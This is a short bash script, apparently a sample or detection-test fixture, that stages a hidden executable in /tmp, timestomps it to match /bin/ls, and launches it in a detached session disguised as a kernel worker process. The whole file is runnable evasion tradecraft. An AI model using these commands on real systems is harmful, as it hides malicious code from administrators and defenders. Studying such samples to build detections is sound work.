#!/bin/bash
# Copycat variant: staged hidden executable, executable chmod on a variable,
# detached shell session that adopts a kernel-worker argv[0].
PAYLOAD=/tmp/.stager
chmod +x "$PAYLOAD"; touch -r /bin/ls "$PAYLOAD"
setsid bash -c "exec -a '[kworker/u8:2-io]' $PAYLOAD"
